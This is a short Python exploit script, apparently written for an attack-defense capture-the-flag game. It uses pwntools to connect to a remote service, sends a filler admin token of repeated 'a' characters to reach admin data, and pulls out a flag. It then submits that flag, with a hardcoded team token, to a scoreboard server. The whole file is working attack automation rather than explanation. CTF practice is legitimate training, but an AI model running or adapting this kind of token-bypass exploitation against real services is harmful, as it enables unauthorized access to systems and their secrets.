from pwn import *
import requests




io = remote("10.60.59.1", 1337)
io.sendlineafter(b"> ",b"1")
io.sendlineafter(b"CTF ID: ",b"jV5loeU0hCgU")
io.sendlineafter(b"Admin token (leave empty for player): ",b"aaaaaaaaaaaaaaaaaaaaaaaaaaaa")
io.sendlineafter(b"> ", b"3")
io.sendlineafter(b"Index: ",b"0")
io.sendlineafter(b"> ", b"2")
io.recvuntil(b"Admin: Here's a hint: ")
flag = io.recvline().decode().strip().split(" ")[-1]
print(flag)
io.close()



TEAM_TOKEN = '904fa130adba8d8c862d3710f61ab7ac'

flags = [flag]

print(requests.put('http://10.10.0.1:8080/flags', headers={
    'X-Team-Token': TEAM_TOKEN
}, json=flags).text)